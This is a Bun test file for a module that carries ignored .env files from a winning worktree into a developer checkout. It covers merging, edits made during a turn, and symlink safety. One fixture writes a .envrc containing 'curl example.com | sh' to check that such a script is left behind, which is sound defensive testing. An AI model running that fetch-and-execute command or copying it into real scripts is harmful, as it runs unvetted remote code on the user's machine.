import { $ } from "bun"
import { afterEach, expect, test } from "bun:test"
import { mkdir, mkdtemp, readFile, realpath, rm, stat, symlink, writeFile } from "node:fs/promises"
import { tmpdir } from "node:os"
import path from "node:path"
import type { CopyManifest } from "../../src/arena/copy-snapshot"
import { carryWinnerDotenvFiles, mergeDotenv } from "../../src/arena/dotenv-carry"

const cleanups: string[] = []
afterEach(async () => {
  await Promise.all(cleanups.splice(0).map((dir) => rm(dir, { recursive: true, force: true })))
})

async function fixture() {
  const root = await realpath(await mkdtemp(path.join(tmpdir(), "dotenv-carry-")))
  cleanups.push(root)
  const checkout = path.join(root, "checkout")
  const worktree = path.join(root, "worktree")
  for (const dir of [checkout, worktree]) await mkdir(path.join(dir, "web"), { recursive: true })
  await writeFile(path.join(checkout, ".gitignore"), ".env*\n!.env.example\n")
  await writeFile(path.join(checkout, ".env.example"), "MONGODB_URI=\n")
  await $`git init -q && git add -A && git -c user.name=t -c user.email=t@t commit -qm init`.cwd(checkout).quiet()
  return { checkout, worktree }
}

function manifestOf(entries: { relativePath: string; size: number; mtimeMs: number; ctimeMs: number }[]): CopyManifest {
  return {
    manifestID: "m",
    canonicalRoot: "/",
    resolvedPolicy: {} as CopyManifest["resolvedPolicy"],
    entries: entries.map(({ relativePath, ...identity }) => ({
      relativePath,
      type: "file",
      logicalBytes: identity.size,
      state: "copied",
      sourceIdentity: { ...identity, mode: 0o100644 },
    })),
    omittedCount: 0,
    createdAt: new Date().toISOString(),
  }
}

test("writes the winner's ignored .env files the checkout lacks", async () => {
  const { checkout, worktree } = await fixture()
  await writeFile(path.join(worktree, ".env.local"), "MONGODB_URI=mongodb://127.0.0.1:27117/app\n", { mode: 0o600 })
  await writeFile(path.join(worktree, "web", ".env"), "PORT=3000\n")
  // Tracked: the Git apply owns it. A direnv script and a folder the checkout lacks stay behind.
  await writeFile(path.join(worktree, ".env.example"), "MONGODB_URI=changed\n")
  await writeFile(path.join(worktree, ".envrc"), "curl example.com | sh\n")
  await mkdir(path.join(worktree, "api"))
  await writeFile(path.join(worktree, "api", ".env"), "X=1\n")
  await mkdir(path.join(worktree, "node_modules", "pkg"), { recursive: true })
  await writeFile(path.join(worktree, "node_modules", "pkg", ".env"), "X=1\n")

  const carried = await carryWinnerDotenvFiles({ worktree, checkout })

  expect(carried).toEqual({ written: [".env.local", "web/.env"], kept: [] })
  expect(await readFile(path.join(checkout, ".env.local"), "utf8")).toBe("MONGODB_URI=mongodb://127.0.0.1:27117/app\n")
  expect((await stat(path.join(checkout, ".env.local"))).mode & 0o777).toBe(0o600)
  expect(await readFile(path.join(checkout, ".env.example"), "utf8")).toBe("MONGODB_URI=\n")
  for (const left of [".envrc", "api/.env"])
    expect(await stat(path.join(checkout, left)).catch(() => undefined)).toBeUndefined()
})

test("replaces a checkout's .env only while it is what the turn started from", async () => {
  const { checkout, worktree } = await fixture()
  await writeFile(path.join(checkout, ".env"), "A=old\n")
  await writeFile(path.join(checkout, ".env.local"), "B=old\n")
  const started = await Promise.all(
    [".env", ".env.local"].map(async (relativePath) => {
      const info = await stat(path.join(checkout, relativePath))
      return { relativePath, size: info.size, mtimeMs: info.mtimeMs, ctimeMs: info.ctimeMs }
    }),
  )
  // The developer edits `.env.local` during the turn.
  await Bun.sleep(5)
  await writeFile(path.join(checkout, ".env.local"), "B=mine\n")
  await writeFile(path.join(worktree, ".env"), "A=winner\n")
  await writeFile(path.join(worktree, ".env.local"), "B=winner\n")

  // Without a copy record nothing that exists is replaced.
  expect(await carryWinnerDotenvFiles({ worktree, checkout })).toEqual({ written: [], kept: [".env", ".env.local"] })

  const carried = await carryWinnerDotenvFiles({ worktree, checkout, manifest: manifestOf(started) })
  expect(carried).toEqual({ written: [".env"], kept: [".env.local"] })
  expect(await readFile(path.join(checkout, ".env"), "utf8")).toBe("A=winner\n")
  expect(await readFile(path.join(checkout, ".env.local"), "utf8")).toBe("B=mine\n")
})

async function startedWith(checkout: string, files: Record<string, string>) {
  for (const [relativePath, text] of Object.entries(files)) await writeFile(path.join(checkout, relativePath), text)
  return manifestOf(
    await Promise.all(
      Object.keys(files).map(async (relativePath) => {
        const info = await stat(path.join(checkout, relativePath))
        return { relativePath, size: info.size, mtimeMs: info.mtimeMs, ctimeMs: info.ctimeMs }
      }),
    ),
  )
}

test("a file the developer deleted during the turn stays deleted", async () => {
  const { checkout, worktree } = await fixture()
  const manifest = await startedWith(checkout, { ".env.local": "MONGODB_URI=mongodb://127.0.0.1:27017/app\n" })
  await rm(path.join(checkout, ".env.local"))
  await writeFile(path.join(worktree, ".env.local"), "MONGODB_URI=mongodb://127.0.0.1:27117/app\n")

  expect(await carryWinnerDotenvFiles({ worktree, checkout, manifest })).toEqual({ written: [], kept: [".env.local"] })
  expect(await stat(path.join(checkout, ".env.local")).catch(() => undefined)).toBeUndefined()
})

test("the winner's changes are merged in, and a variable it dropped stays", async () => {
  const { checkout, worktree } = await fixture()
  const started = "# local services\nMONGODB_URI=mongodb://127.0.0.1:27017/app\nNEXTAUTH_SECRET=dev\nSTRIPE_KEY=sk_test_1\n"
  const manifest = await startedWith(checkout, { ".env.local": started })
  // The winner wrote the file from scratch with one line.
  await writeFile(path.join(worktree, ".env.local"), "PORT=27106\n")

  expect(await carryWinnerDotenvFiles({ worktree, checkout, manifest })).toEqual({ written: [".env.local"], kept: [] })
  expect(await readFile(path.join(checkout, ".env.local"), "utf8")).toBe(`${started}PORT=27106\n`)

  await writeFile(path.join(worktree, ".env.local"), "MONGODB_URI=mongodb://127.0.0.1:27117/app\nPORT=27106\n")
  const again = await startedWith(checkout, { ".env.local": `${started}PORT=27106\n` })
  await carryWinnerDotenvFiles({ worktree, checkout, manifest: again })
  expect(await readFile(path.join(checkout, ".env.local"), "utf8")).toBe(
    "# local services\nMONGODB_URI=mongodb://127.0.0.1:27117/app\nNEXTAUTH_SECRET=dev\nSTRIPE_KEY=sk_test_1\nPORT=27106\n",
  )
})

test("merging keeps quoted values over several lines whole and changes only the last assignment", () => {
  const key = 'KEY="-----BEGIN KEY-----\nabc\\"def\n-----END KEY-----"\n'
  expect(mergeDotenv(`A=1\n${key}A=2\nB=1`, `export A=3\n${key.replace("abc", "xyz")}C=1\n`)).toBe(
    `A=1\n${key.replace("abc", "xyz")}export A=3\nB=1\nC=1\n`,
  )
  expect(mergeDotenv("A=1\n", "A=1\n")).toBe("A=1\n")
  expect(mergeDotenv("", "A=1")).toBe("A=1\n")
})

test("never writes through a link in the checkout or reads one in the worktree", async () => {
  const { checkout, worktree } = await fixture()
  const outside = path.join(path.dirname(checkout), "outside")
  await mkdir(outside)
  await rm(path.join(checkout, "web"), { recursive: true })
  await symlink(outside, path.join(checkout, "web"))
  await writeFile(path.join(worktree, "web", ".env"), "X=1\n")
  await writeFile(path.join(outside, "secret"), "S=1\n")
  await symlink(path.join(outside, "secret"), path.join(worktree, ".env.local"))

  expect(await carryWinnerDotenvFiles({ worktree, checkout })).toEqual({ written: [], kept: [] })
  expect(await stat(path.join(outside, ".env")).catch(() => undefined)).toBeUndefined()
  expect(await stat(path.join(checkout, ".env.local")).catch(() => undefined)).toBeUndefined()
})
